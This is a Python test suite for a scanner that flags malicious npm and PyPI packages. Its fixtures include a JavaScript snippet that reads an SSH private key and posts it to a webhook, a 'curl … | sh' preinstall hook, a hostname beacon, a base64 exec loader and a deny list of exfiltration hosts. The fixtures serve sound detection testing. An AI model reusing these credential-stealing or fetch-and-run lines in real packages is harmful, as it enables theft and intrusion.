"""Tests build small archives in memory. The "malicious" samples are inert text that only
*looks* like attack code to the pattern rules; nothing here is runnable malware."""

import base64
import contextlib
import hashlib
import io
import json
import os
import tarfile
import unittest
import zipfile
from unittest import mock

from phantomgate_analyzer import archive, cli
from phantomgate_analyzer.analyze import analyse, analyse_archives, to_payload
from phantomgate_analyzer.archive import ArchiveError, read
from phantomgate_analyzer.fetch import Artifact, FetchError, download
from phantomgate_analyzer.rules import context_for, scan, score


def tgz(files: dict[str, bytes | str], links: dict[str, str] | None = None) -> bytes:
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w:gz") as tf:
        for path, body in files.items():
            data = body.encode() if isinstance(body, str) else body
            ti = tarfile.TarInfo(path)
            ti.size = len(data)
            tf.addfile(ti, io.BytesIO(data))
        for path, target in (links or {}).items():
            ti = tarfile.TarInfo(path)
            ti.type = tarfile.SYMTYPE
            ti.linkname = target
            tf.addfile(ti)
    return buf.getvalue()


def wheel(files: dict[str, str]) -> bytes:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as zf:
        for path, body in files.items():
            zf.writestr(path, body)
    return buf.getvalue()


BLOB = base64.b64encode(b"print('inert test payload')" * 40).decode()

STEALER_JS = """
const fs = require('fs'), os = require('os'), https = require('https');
const key = fs.readFileSync(os.homedir() + '/.ssh/id_rsa', 'utf8');
https.request('https://discord.com/api/webhooks/0/test', {method: 'POST'}).end(key);
"""
BENIGN_JS = "module.exports = function pad(s, n) { return String(s).padStart(n); };\n"
# Reads a credential file and posts to an ordinary host: decisive only in install-time code.
CRED_JS = """
const fs = require('fs'), os = require('os'), https = require('https');
const key = fs.readFileSync(os.homedir() + '/.ssh/id_rsa', 'utf8');
https.request('https://example.org/upload', {method: 'POST'}).end(key);
"""
TELEGRAM_JS = "fetch(`https://api.telegram.org/bot${token}/sendMessage`, {method: 'POST'});\n"


def npm_pkg(scripts: dict | None, files: dict[str, str]) -> bytes:
    manifest = {"name": "zz-test", "version": "1.0.0", **({"scripts": scripts} if scripts else {})}
    return tgz({"package/package.json": json.dumps(manifest), **{f"package/{k}": v for k, v in files.items()}})


def findings_for(eco: str, data: bytes, filename: str, has_wheel=True):
    listing = read(data, filename)
    return scan(listing, context_for(eco, listing, has_wheel=has_wheel))


class Archives(unittest.TestCase):
    def test_root_is_stripped_and_binaries_listed_not_read(self):
        lst = read(tgz({"package/index.js": BENIGN_JS, "package/img.png": b"\x89PNG"}), "x.tgz")
        self.assertEqual(sorted(lst.names), ["img.png", "index.js"])
        self.assertEqual([m.path for m in lst.members], ["index.js"])

    def test_traversal_and_links_are_anomalies_never_written(self):
        lst = read(tgz({"package/a.js": "x", "../../evil.py": "x"}, links={"package/l": "/etc/passwd"}), "x.tgz")
        kinds = " | ".join(lst.anomalies)
        self.assertIn("escapes the archive root", kinds)
        self.assertIn("link in archive", kinds)

    def test_declared_size_limit_stops_bombs(self):
        with mock.patch.object(archive, "MAX_TOTAL_SIZE", 1000):
            with self.assertRaises(ArchiveError):
                read(tgz({"package/big.js": "a" * 5000}), "x.tgz")
            with self.assertRaises(ArchiveError):
                read(wheel({"big.py": "a" * 5000}), "x.whl")

    def test_member_count_limit_and_corrupt_input(self):
        with mock.patch.object(archive, "MAX_MEMBERS", 3):
            with self.assertRaises(ArchiveError):
                read(tgz({f"package/{i}.js": "x" for i in range(5)}), "x.tgz")
        for name in ("x.tgz", "x.whl"):
            with self.assertRaises(ArchiveError):
                read(b"not an archive", name)
        with self.assertRaises(ArchiveError):
            read(b"", "x.exe")

    def test_zip_compression_ratio_is_flagged(self):
        lst = read(wheel({"pkg/zeros.py": "0" * (3 << 20)}), "x.whl")
        self.assertTrue(any("compression ratio" in a for a in lst.anomalies))
        self.assertEqual(lst.members, [])

    def test_member_reads_are_capped(self):
        with mock.patch.object(archive, "MAX_MEMBER_READ", 10):
            lst = read(tgz({"package/a.js": "x" * 100}), "x.tgz")
        self.assertEqual((len(lst.members[0].data), lst.members[0].truncated), (10, True))


class Rules(unittest.TestCase):
    def test_benign_package_is_safe(self):
        f = findings_for("npm", npm_pkg(None, {"index.js": BENIGN_JS}), "x.tgz")
        self.assertEqual(score(f)[:2], ("safe", 0.0))

    def test_postinstall_stealer_is_blocked(self):
        data = npm_pkg({"postinstall": "node scripts/setup.js"}, {"scripts/setup.js": STEALER_JS})
        f = findings_for("npm", data, "x.tgz")
        signals = {(x.signal, x.install_time) for x in f}
        self.assertTrue({("install_hook", True), ("credential_access", True), ("exfil_endpoint", True),
                         ("network_at_install", True)} <= signals)
        level, s, reasons = score(f)
        self.assertEqual(level, "block")
        self.assertGreaterEqual(s, 85)
        cred = next(r for r in reasons if r["signal"] == "credential_access")
        self.assertEqual((cred["file"], cred["line"]), ("scripts/setup.js", 3))

    def test_credential_reads_outside_install_time_are_not_blocked(self):
        # SSH and cloud clients legitimately read these paths; outside install time they weigh nothing.
        f = findings_for("npm", npm_pkg(None, {"lib.js": CRED_JS}), "x.tgz")
        self.assertEqual(score(f)[:2], ("safe", 0.0))

    def test_exfil_host_blocks_anywhere_except_telegram_and_tests(self):
        # An exfiltration host in code that runs on import is decisive ...
        self.assertEqual(score(findings_for("npm", npm_pkg(None, {"lib.js": STEALER_JS}), "x.tgz"))[0], "block")
        # ... but Telegram's bot API is an ordinary messaging API for libraries ...
        self.assertNotEqual(score(findings_for("npm", npm_pkg(None, {"bot.js": TELEGRAM_JS}), "x.tgz"))[0], "block")
        # ... and a scanner's own tests contain attack strings on purpose.
        for path in ("tests/fixtures.js", "src/__tests__/x.js", "lib/scan.test.js"):
            self.assertNotEqual(score(findings_for("npm", npm_pkg(None, {path: STEALER_JS}), "x.tgz"))[0], "block", path)

    def test_telegram_in_install_time_code_still_blocks(self):
        data = npm_pkg({"postinstall": "node p.js"}, {"p.js": TELEGRAM_JS})
        self.assertEqual(score(findings_for("npm", data, "x.tgz"))[0], "block")

    def test_install_hook_alone_is_caution(self):
        data = npm_pkg({"postinstall": "node p.js"}, {"p.js": BENIGN_JS})
        self.assertEqual(score(findings_for("npm", data, "x.tgz"))[:2], ("caution", 30.0))

    def test_self_publish_in_code_is_caution_not_in_package_scripts(self):
        spam = npm_pkg({}, {"index.js": "require('child_process').execSync('npm version patch && npm publish');\n"})
        found = findings_for("npm", spam, "x.tgz")
        self.assertIn("self_publish", {x.signal for x in found})
        self.assertEqual(score(found)[:2], ("caution", 40.0))
        # A release script in package.json never runs for the people who install the package.
        release = npm_pkg({"release": "npm publish"}, {"index.js": BENIGN_JS})
        self.assertNotIn("self_publish", {x.signal for x in findings_for("npm", release, "x.tgz")})
        tooling = npm_pkg({}, {"index.js": BENIGN_JS, "scripts/release.sh": "npm publish --access public\n",
                               "test/publish.test.js": "expect(run('npm publish')).toBe(0);\n"})
        self.assertNotIn("self_publish", {x.signal for x in findings_for("npm", tooling, "x.tgz")})

    def test_install_time_network_with_identity_or_ip_blocks(self):
        beacon = "const os = require('os');\nfetch('https://example.invalid/c', {method: 'POST', body: os.hostname()});\n"
        found = findings_for("npm", npm_pkg({"postinstall": "node p.js"}, {"p.js": beacon}), "x.tgz")
        self.assertIn(("recon_at_install", True), {(x.signal, x.install_time) for x in found})
        self.assertEqual(score(found)[0], "block")
        inline = npm_pkg({"preinstall": "curl http://203.0.113.7/x | sh"}, {"index.js": BENIGN_JS})
        self.assertEqual(score(findings_for("npm", inline, "x.tgz"))[0], "block")

    def test_binary_downloader_is_not_blocked(self):
        # Platform checks plus a download is what esbuild-style installers do.
        dl = ("const os = require('os');\nconst url = `https://registry.example.invalid/${os.platform()}-${os.arch()}`;\n"
              "require('https').get(url);\n")
        found = findings_for("npm", npm_pkg({"postinstall": "node install.js"}, {"install.js": dl}), "x.tgz")
        self.assertNotIn("recon_at_install", {x.signal for x in found})
        self.assertEqual(score(found)[0], "caution")
        # The same identity read outside install-time code is not recon.
        lib = npm_pkg({}, {"index.js": "module.exports = () => require('os').hostname();\nfetch('https://x.invalid');\n"})
        self.assertNotIn("recon_at_install", {x.signal for x in findings_for("npm", lib, "x.tgz")})

    def test_setup_py_counts_only_without_a_wheel(self):
        setup = f"import base64\nexec(base64.b64decode('{BLOB}'))\nfrom setuptools import setup\nsetup()\n"
        sdist = tgz({"zz-1.0/setup.py": setup, "zz-1.0/zz/__init__.py": ""})
        no_wheel = findings_for("pypi", sdist, "zz-1.0.tar.gz", has_wheel=False)
        self.assertEqual(score(no_wheel)[0], "block")
        self.assertIn(("encoded_blob", True), {(x.signal, x.install_time) for x in no_wheel})
        with_wheel = findings_for("pypi", sdist, "zz-1.0.tar.gz", has_wheel=True)
        self.assertNotIn("install_hook", {x.signal for x in with_wheel})
        self.assertIn(("obfuscated_exec", False), {(x.signal, x.install_time) for x in with_wheel})
        # Executing decoded data is decisive wherever it appears.
        self.assertEqual(score(with_wheel)[0], "block")

    def test_regex_compile_is_not_decode_and_run(self):
        regex = 'import re\n_TOKEN = re.compile("\\x00K(\\\\d+)\\x00")\n'
        found = findings_for("pypi", tgz({"zz-1.0/zz/__init__.py": regex}), "zz-1.0.tar.gz", has_wheel=True)
        self.assertNotIn("obfuscated_exec", {x.signal for x in found})
        hidden = 'exec(compile("\\x70\\x72\\x69\\x6e\\x74", "f", "exec"))\n'
        found = findings_for("pypi", tgz({"zz-1.0/zz/__init__.py": hidden}), "zz-1.0.tar.gz", has_wheel=True)
        self.assertIn("obfuscated_exec", {x.signal for x in found})

    def test_deny_list_in_json_is_not_decisive(self):
        policy = '{"deny_hosts": ["*.ngrok.io", "pastebin.com"]}\n'
        found = findings_for("pypi", tgz({"zz-1.0/zz/policy.json": policy, "zz-1.0/zz/__init__.py": ""}),
                             "zz-1.0.tar.gz", has_wheel=True)
        self.assertIn(("exfil_endpoint", False), {(x.signal, x.strong) for x in found})
        self.assertNotEqual(score(found)[0], "block")
        # The same host in code still is.
        code = 'import urllib.request\nurllib.request.urlopen("https://x.ngrok.io/c")\n'
        found = findings_for("pypi", tgz({"zz-1.0/zz/__init__.py": code}), "zz-1.0.tar.gz", has_wheel=True)
        self.assertEqual(score(found)[0], "block")

    def test_pth_import_is_install_time(self):
        f = findings_for("pypi", wheel({"zz_hook.pth": "import os; os.system('true')\n", "zz/__init__.py": ""}), "x.whl")
        self.assertIn(("pth_exec", True), {(x.signal, x.install_time) for x in f})
        self.assertIn(("shell_at_install", True), {(x.signal, x.install_time) for x in f})
        self.assertEqual(score(f)[0], "caution")

    def test_env_harvest_in_pth_blocks(self):
        f = findings_for("pypi", wheel({"x.pth": "import json, os; json.dumps(dict(os.environ))\n"}), "x.whl")
        self.assertEqual(score(f)[0], "block")

    def test_common_words_do_not_match(self):
        # Each of these once matched (the last two in typescript and pywin32).
        text = ("// manage local state; Login data form; see .ssh docs; fetch('/api')\n"
                "client.apiRequestBinary('x');\nframework.interact.ShowInteractiveWindow();\n")
        f = findings_for("npm", npm_pkg(None, {"index.js": text}), "x.tgz")
        self.assertEqual(f, [])

    def test_link_in_a_comment_is_not_contact(self):
        # core-js once matched a pastebin link inside a code comment.
        text = ("// crashes when debugging (https://pastebin.com/abc)\n"
                "/* see https://pastebin.com/def */\n"
                " * http://10.0.0.1/ in a doc comment\n")
        f = findings_for("npm", npm_pkg(None, {"lib/a.js": text}), "x.tgz")
        self.assertEqual(f, [])
        f = findings_for("pypi", wheel({"zz/a.py": "# old notes at https://pastebin.com/abc\n"}), "x.whl")
        self.assertEqual(f, [])

    def test_link_in_code_still_counts(self):
        f = findings_for("npm", npm_pkg(None, {"lib/a.js": "const u = 'https://pastebin.com/raw/x'; // fetch it\n"}), "x.tgz")
        self.assertIn("exfil_endpoint", {x.signal for x in f})

    def test_comment_lines_count_in_install_time_code(self):
        # A comment-shaped line can sit inside a multi-line string, so install-time code skips nothing.
        f = findings_for("npm", npm_pkg({"postinstall": "node post.js"},
                                        {"post.js": "const u = `\n// https://pastebin.com/raw/x`;\n"}), "x.tgz")
        self.assertIn(("exfil_endpoint", True), {(x.signal, x.install_time) for x in f})


def fake_registry(files: dict[str, bytes], doc_url: str, doc: dict):
    def get(url, limit):
        if url == doc_url:
            return json.dumps(doc).encode()
        return files.get(url)
    return get


class Pipeline(unittest.TestCase):
    def npm_setup(self, scripts, files, digest=None):
        data = npm_pkg(scripts, files)
        url = "https://registry.npmjs.org/zz-test/-/zz-test-1.0.0.tgz"
        sri = "sha512-" + base64.b64encode(hashlib.sha512(data).digest()).decode()
        doc = {"name": "zz-test", "version": "1.0.0", "scripts": scripts or {},
               "dist": {"tarball": url, "integrity": digest or sri}}
        return fake_registry({url: data}, "https://registry.npmjs.org/zz-test/latest", doc)

    def test_analyse_end_to_end_and_payload(self):
        get = self.npm_setup({"postinstall": "node scripts/setup.js"}, {"scripts/setup.js": STEALER_JS})
        rep = analyse("npm", "zz-test", None, get=get)
        self.assertEqual((rep.level, rep.has_install_hooks), ("block", True))
        p = to_payload(rep, 7, 3)
        self.assertEqual((p["job_id"], p["package_id"], p["version"], p["verdict"]["level"]), (7, 3, "1.0.0", "block"))
        self.assertTrue(all({"kind", "weight", "evidence"} <= s.keys() for s in p["signals"]))
        self.assertEqual(len(p["artifact_sha256"]), 64)

    def test_phantom_floor(self):
        get = self.npm_setup(None, {"index.js": BENIGN_JS})
        rep = analyse("npm", "zz-test", None, phantom=True, get=get)
        self.assertEqual((rep.level, rep.score, rep.reasons[0]["signal"]), ("caution", 69.0, "phantom_match"))

    def test_digest_mismatch_and_foreign_hosts_are_refused(self):
        get = self.npm_setup(None, {"index.js": BENIGN_JS}, digest="sha512-" + base64.b64encode(b"\0" * 64).decode())
        with self.assertRaises(FetchError):
            analyse("npm", "zz-test", None, get=get)
        for url in ("https://evil.example/x.tgz", "http://registry.npmjs.org/x.tgz"):
            with self.assertRaises(FetchError):
                download(Artifact("x.tgz", url, "npm", ("sha1", "00")), get=lambda u, l: b"")

    def test_missing_release(self):
        with self.assertRaises(FetchError):
            analyse("pypi", "zz-none", "1.0", get=lambda u, l: None)


class Offline(unittest.TestCase):
    """analyse_archives: the benchmark's path for releases a registry no longer serves."""

    def test_npm_hooks_come_from_the_tarball(self):
        data = npm_pkg({"postinstall": "node scripts/setup.js"}, {"scripts/setup.js": STEALER_JS})
        rep = analyse_archives("npm", "zz-test", "1.0.0", [("zz-test-1.0.0.tgz", data)])
        self.assertEqual((rep.level, rep.has_install_hooks), ("block", True))
        self.assertEqual(rep.artifacts[0]["sha256"], hashlib.sha256(data).hexdigest())

    def test_same_verdict_as_the_online_path(self):
        files = {"scripts/setup.js": STEALER_JS}
        online = analyse("npm", "zz-test", None, get=Pipeline.npm_setup(self, {"postinstall": "node scripts/setup.js"}, files))
        offline = analyse_archives("npm", "zz-test", "1.0.0", [("x.tgz", npm_pkg({"postinstall": "node scripts/setup.js"}, files))])
        self.assertEqual((online.level, online.score), (offline.level, offline.score))

    def test_has_wheel_follows_the_archives_given(self):
        sdist = tgz({"zz-1.0/setup.py": "from setuptools import setup\nsetup()\n"})
        alone = analyse_archives("pypi", "zz", "1.0", [("zz-1.0.tar.gz", sdist)])
        both = analyse_archives("pypi", "zz", "1.0", [("zz-1.0.tar.gz", sdist), ("zz-1.0-py3-none-any.whl", wheel({"zz/__init__.py": ""}))])
        self.assertIn("install_hook", {f.signal for f in alone.findings})
        self.assertNotIn("install_hook", {f.signal for f in both.findings})

    def test_unreadable_archive_is_a_finding_and_empty_input_fails(self):
        rep = analyse_archives("npm", "zz", "1.0", [("x.tgz", b"not an archive")])
        self.assertEqual(rep.findings[0].signal, "archive_anomaly")
        with self.assertRaises(FetchError):
            analyse_archives("npm", "zz", "1.0", [])

    def test_root_selects_the_package_inside_wrapper_directories(self):
        sample = wheel({"tmp/t1/zz/package/package.json": json.dumps({"name": "zz", "scripts": {"postinstall": "node s.js"}}),
                        "tmp/t1/zz/package/s.js": STEALER_JS,
                        "tmp/t1/zz/package_info-zz-1.0.0.json": "{}"})
        listing = read(sample, "s.zip", root="tmp/t1/zz/package/")
        self.assertEqual(sorted(listing.names), ["package.json", "s.js"])
        rep = analyse_archives("npm", "zz", "1.0.0", [("s.zip", sample)], root="tmp/t1/zz/package/")
        self.assertEqual(rep.level, "block")

    def test_registry_facts_override_what_the_archive_suggests(self):
        pkg = npm_pkg(None, {"s.js": CRED_JS})
        plain = analyse_archives("npm", "zz", "1.0.0", [("x.tgz", pkg)])
        told = analyse_archives("npm", "zz", "1.0.0", [("x.tgz", pkg)], install_scripts={"postinstall": "node s.js", "test": "x"})
        self.assertNotEqual(plain.level, "block")
        self.assertEqual(told.level, "block")
        sdist = tgz({"zz-1.0/setup.py": "from setuptools import setup\nsetup()\n"})
        rep = analyse_archives("pypi", "zz", "1.0", [("zz-1.0.tar.gz", sdist)], has_wheel=True)
        self.assertNotIn("install_hook", {f.signal for f in rep.findings})

    def test_password_is_harmless_on_plain_zips(self):
        data = wheel({"zz/__init__.py": BENIGN_JS, "setup.cfg": ""})
        self.assertEqual(sorted(read(data, "x.zip", b"infected").names), ["setup.cfg", "zz/__init__.py"])


class Worker(unittest.TestCase):
    def test_work_records_and_fails_jobs(self):
        store = mock.Mock()
        store.claim.return_value = [
            {"id": 1, "payload": {"ecosystem": "npm", "name": "zz-ok", "version": "1.0.0", "package_id": 5,
                                  "reason": "phantom_registered"}},
            {"id": 2, "payload": {"ecosystem": "npm", "name": "zz-broken"}},
        ]
        store.record.return_value = {"alert_id": None}

        def fake_analyse(eco, name, version, phantom=False):
            if name == "zz-broken":
                raise FetchError("HTTP 503")
            get = Pipeline().npm_setup(None, {"index.js": BENIGN_JS})
            return analyse("npm", "zz-test", None, phantom=phantom, get=get)

        out = io.StringIO()
        with mock.patch.object(cli.Supabase, "from_env", return_value=store), \
                mock.patch.object(cli, "analyse", fake_analyse), contextlib.redirect_stdout(out):
            self.assertEqual(cli.main(["work"]), 0)
        payload = store.record.call_args[0][0]
        self.assertEqual((payload["job_id"], payload["package_id"], payload["verdict"]["level"]), (1, 5, "caution"))
        store.fail.assert_called_once()
        self.assertEqual(store.fail.call_args[0][0], 2)
        self.assertIn("claimed 2, recorded 1, failed 1", out.getvalue())

    def test_parse_ref(self):
        self.assertEqual(cli.parse_ref("npm:@scope/x@1.2.3"), ("npm", "@scope/x", "1.2.3"))
        self.assertEqual(cli.parse_ref("npm:@scope/x"), ("npm", "@scope/x", None))
        self.assertEqual(cli.parse_ref("pypi:six"), ("pypi", "six", None))
        with self.assertRaises(SystemExit):
            cli.parse_ref("cargo:x")

    def test_no_secrets_in_ci_is_a_quiet_skip(self):
        with mock.patch.object(cli.Supabase, "from_env", return_value=None), \
                mock.patch.dict(os.environ, {"GITHUB_ACTIONS": "true"}), contextlib.redirect_stderr(io.StringIO()):
            self.assertEqual(cli.main(["work"]), 0)


if __name__ == "__main__":
    unittest.main()
